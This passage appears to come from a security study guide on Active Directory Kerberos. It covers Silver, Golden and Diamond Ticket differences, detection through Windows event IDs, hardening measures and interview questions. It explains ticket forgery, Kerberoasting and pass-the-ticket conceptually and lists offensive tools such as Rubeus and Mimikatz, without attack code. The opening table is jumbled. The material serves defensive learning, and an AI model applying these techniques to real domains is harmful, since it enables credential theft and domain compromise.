Additional        Matching target   Compromised       Valid domain requirement       service and SPN   `krbtgt` material credentials and DC connectivity

Scope             One service on    Potentially       Potentially one host          domain-wide       domain-wide

Initial DC        No normal TGS     No genuine TGT    A genuine TGT interaction       request is        request is        request occurs required for the  required for the  first forged ticket     forged ticket

Defensive focus   Service-side      Kerberos          Correlation of telemetry and     anomalies and     legitimate service-account   `krbtgt`          authentication protection        protection        with PAC anomalies -----------------------------------------------------------------------

### 7.10.5 Detection Considerations

The three techniques create different investigation opportunities:

- **Silver Ticket:** The forged service ticket may be presented directly to the target service without a corresponding TGS request to the Domain Controller. Review service-side logs and unusual access on the target host.
- **Golden Ticket:** Investigate unusual ticket lifetimes, unexpected encryption types, anomalous group claims and suspicious Kerberos activity.
- **Diamond Ticket:** Correlate the legitimate TGT request with endpoint telemetry, PAC-related anomalies and unexpected privileged access.

No single indicator is sufficient on its own. Baseline normal Kerberos encryption types, ticket lifetimes and authentication patterns before treating an anomaly as malicious.

# 8. Other Useful Kerberos Tools

Here are some tools worth knowing when performing Active Directory security assessments.

| Tool | Primary purpose |
|---|---|
| Impacket | Kerberos enumeration and ticket operations |
| Rubeus | Windows Kerberos interaction and ticket manipulation |
| PowerView | Active Directory enumeration |
| BloodHound | Mapping AD relationships and attack paths |
| John the Ripper | Password recovery and auditing |
| Hashcat | GPU-accelerated password recovery |
| Mimikatz | Credential and Kerberos ticket operations |
| Wireshark | Kerberos traffic analysis |
| NetExec | Active Directory enumeration and assessment |

### Particularly Important Commands

**View Kerberos tickets:**

```cmd
klist
```

**Purge current ticket cache:**

```cmd
klist purge
```

**Query SPNs:**

```cmd
setspn -Q */*
```

**Find duplicate SPNs:**

```cmd
setspn -X
```

**List SPNs associated with an account:**

```cmd
setspn -L accountname
```

---

# 9. Detecting Kerberos Attacks

Understanding exploitation is only half the job.

A security professional should also understand how to identify suspicious Kerberos activity.

## 9.1 Windows Event ID 4769 – Kerberos Service Ticket Operations

Event ID 4769 is generated on a Domain Controller when a Kerberos service ticket is requested.

This is particularly important for Kerberoasting detection.

Potential indicators include:

- An unusual number of TGS requests from a single account.
- Requests for multiple unrelated SPNs in a short period.
- Requests for services that the requesting user does not normally access.
- Unexpected use of RC4 encryption.
- Unusual access patterns involving service accounts.

**Important:** A single 4769 event does not establish that Kerberoasting occurred. Legitimate applications generate these events constantly.

## 9.2 Event ID 4768 – Kerberos TGT Operations

Event ID 4768 relates to Ticket Granting Ticket requests.

It is useful when investigating initial Kerberos authentication and suspicious TGT activity.

## 9.3 Event ID 4771 – Kerberos Pre-Authentication Failure

This event records Kerberos pre-authentication failures.

It can help identify:

- Incorrect password attempts.
- Suspicious authentication activity.
- Potential password guessing.
- Authentication configuration issues.

## 9.4 Event ID 4624 – Successful Logon

Event ID 4624 records successful logons.

It is useful for correlating Kerberos-related activity with subsequent access to systems and resources.

## 9.5 Detection Workflow

```text
Suspicious Kerberos Activity
          |
          v
Review Event ID 4769
          |
          v
Identify Requesting Account
          |
          v
Identify Requested SPNs
          |
          v
Review Encryption Types
          |
          v
Compare Against Normal Behaviour
          |
          v
Correlate with 4624 / 4768
          |
          v
Investigate and Respond
```

For organisations using a SIEM, correlating these events with endpoint telemetry and normal service-access patterns is significantly more useful than relying on one event in isolation.

---

# 10. Mitigating Kerberos Attacks

Kerberos is fundamental to Active Directory. Disabling it is not a realistic security strategy.

Instead, the objective is to harden its configuration.

## 10.1 Use Strong Service Account Passwords

Service accounts should use long, unique and unpredictable passwords.

Avoid:

- Common dictionary words.
- Reused passwords.
- Company names.
- Default passwords.
- Passwords based on usernames.

Long, randomly generated passwords significantly increase the difficulty of offline password recovery.

## 10.2 Implement Group Managed Service Accounts (gMSA)

Group Managed Service Accounts provide automatically managed passwords.

They help eliminate the need for administrators to manually maintain service account passwords.

They are particularly useful for supported Windows services.

## 10.3 Prefer AES Encryption

Where compatibility permits, configure Kerberos to use AES encryption instead of legacy RC4.

However, AES is not a substitute for strong service account passwords.

It raises the cost of offline cracking but does not remove the underlying attack surface.

## 10.4 Apply Least Privilege

Service accounts should only receive the permissions necessary for their intended functions.

Avoid:

- Domain Admin membership.
- Unnecessary local administrator privileges.
- Excessive access to shared folders.
- Broad permissions across the domain.

## 10.5 Audit SPNs

Regularly identify:

- Unnecessary SPNs.
- Orphaned service accounts.
- Duplicate SPNs.
- Accounts with excessive privileges.
- Accounts with weak or non-expiring passwords.

## 10.6 Review Delegation

Audit unconstrained and constrained delegation configurations.

Restrict delegation to only the services and accounts that genuinely require it.

Protect privileged accounts from inappropriate delegation.

## 10.7 Monitor Kerberos Events

Monitor Event IDs:

- 4768.
- 4769.
- 4771.
- 4624.

Pay particular attention to unusual TGS request patterns and unexpected RC4 usage.

---

# 11. Kerberos vs NTLM

Another frequently asked interview question.

Both Kerberos and NTLM are authentication protocols used in Windows environments.

| Feature | Kerberos | NTLM |
|---|---|---|
| Authentication | Ticket-based | Challenge-response |
| Mutual authentication | Supported | Limited |
| Single Sign-On | Supported | More limited |
| Third-party authentication authority | KDC | No equivalent KDC |
| Delegation | Supported | Limited |
| Main cryptographic mechanism | Symmetric-key cryptography | Challenge-response using password-derived secrets |
| Typical use | Modern AD environments | Legacy compatibility and fallback |

Kerberos is generally preferred in Active Directory environments.

NTLM may still be used for legacy applications, workgroups and certain fallback scenarios.

---

# 12. Important Interview Questions

## Fundamentals

**Q1. What is Kerberos?**

A network authentication protocol that uses tickets and symmetric-key cryptography to authenticate users and services.

**Q2. What is a KDC?**

The Key Distribution Center is responsible for Kerberos authentication and ticket issuance. In AD, it runs on Domain Controllers.

**Q3. What is a TGT?**

A Ticket Granting Ticket issued after successful initial authentication. It allows the client to request service tickets.

**Q4. What is a TGS?**

A Ticket Granting Service exchange is used to obtain a service ticket for a specific SPN.

**Q5. What is an SPN?**

A Service Principal Name uniquely identifies a service instance and associates it with its service account.

**Q6. What is PAC?**

A Privileged Attribute Certificate containing authorisation-related information such as user and group security identifiers.

**Q7. What are the three major stages of Kerberos authentication?**

Authentication Service Exchange, Ticket Granting Service Exchange and Client/Server Authentication.

## Attacks

**Q8. What is Kerberoasting?**

Requesting TGS tickets for SPN-associated accounts and attempting offline password recovery against the encrypted ticket material.

**Q9. Does Kerberoasting require Domain Admin privileges?**

No. A regular authenticated domain account can generally request service tickets.

**Q10. What is AS-REP Roasting?**

Targeting accounts with Kerberos pre-authentication disabled to obtain AS-REP material for offline password cracking.

**Q11. Difference between Golden and Silver Tickets?**

Golden Tickets are forged TGTs requiring the `krbtgt` secret. Silver Tickets are forged service tickets requiring the relevant service account secret.

**Q12. What is Pass-the-Ticket?**

Using stolen Kerberos ticket material to authenticate to services without necessarily knowing the user's plaintext password.

**Q13. Why are service accounts targeted?**

They often have SPNs, may use weak or long-lived passwords, and sometimes have excessive privileges.

**Q14. What is Kerberos delegation?**

A mechanism allowing services to authenticate to other services on behalf of a user.

## Detection and Defence

**Q15. Which Windows event is particularly useful for Kerberoasting detection?**

Event ID 4769, which records Kerberos service ticket requests.

**Q16. What does encryption type 0x17 represent?**

RC4-HMAC.

**Q17. How can Kerberoasting be mitigated?**

Use strong service account passwords, gMSAs, AES encryption, least privilege and regular SPN auditing.

**Q18. Does enabling AES completely prevent Kerberoasting?**

No. It makes offline cracking more difficult, but service tickets can still be requested and targeted.

**Q19. Why does Kerberos require time synchronisation?**

It uses timestamps in authentication to help prevent replay attacks.

**Q20. What happens if the KRBTGT account is compromised?**

An attacker may be able to forge TGTs, potentially creating Golden Tickets and establishing extensive domain access.

---

# 13. Final Takeaways

Kerberos is not simply another Windows authentication mechanism. It is one of the fundamental trust systems underpinning Active Directory.

Understanding its architecture is essential to understanding many of the most important Active Directory attacks.

The key concepts to remember:

1. **KDC:** Central Kerberos authentication authority.
2. **TGT:** Used to request service tickets.
3. **TGS:** Used to obtain a ticket for a specific service.
4. **SPN:** Identifies a service and its associated account.
5. **PAC:** Carries authorisation-related information.
6. **Kerberoasting:** Offline password cracking against retrieved service ticket material.
7. **AS-REP Roasting:** Targets accounts without pre-authentication.
8. **Golden Ticket:** Forged TGT using the KRBTGT secret.
9. **Silver Ticket:** Forged service ticket using a service account secret.
10. **Pass-the-Ticket:** Reuses stolen Kerberos tickets.
11. **Delegation:** Allows services to act on behalf of users.
12. **Defence:** Strong passwords, gMSAs, AES, least privilege and monitoring.

Most importantly, understanding the protocol's legitimate functionality makes it much easier to understand how attackers abuse it.

---

# 📚 References

## Official Documentation & Research

- [Microsoft Learn – Kerberos Authentication Overview](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-authentication-overview)
- [Microsoft Learn – Service Principal Names](https://learn.microsoft.com/en-us/windows/win32/ad/service-principal-names)
- [Microsoft Learn – Detect and Remediate RC4 Usage in Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [MITRE ATT&CK – Steal or Forge Kerberos Tickets (T1558)](https://attack.mitre.org/techniques/T1558/)
- [MITRE ATT&CK – Kerberoasting (T1558.003)](https://attack.mitre.org/techniques/T1558/003/)
- [MITRE ATT&CK – AS-REP Roasting (T1558.004)](https://attack.mitre.org/techniques/T1558/004/)
- [Impacket](https://github.com/fortra/impacket)
- [Rubeus](https://github.com/GhostPack/Rubeus)
- [John the Ripper](https://www.openwall.com/john/)

## My Projects

- [AD Genesis – Automated Active Directory Provisioning & Workstation Administration](https://github.com/AdityaBhatt3010/AD-Genesis)
- [AD Reaper - Active Directory Enumeration, Exploitation & Attack-Path Analysis](https://github.com/AdityaBhatt3010/AD-Reaper)
- [CrackMapExec – Active Directory Exploitation & Enumeration](https://github.com/AdityaBhatt3010/CrackMapExec-Active-Directory-Exploitation-and-Enumeration)
- [BloodHound – Active Directory Enumeration](https://github.com/AdityaBhatt3010/BloodHound-Active-Directory-Enumeration)

---

**End of Guide.**
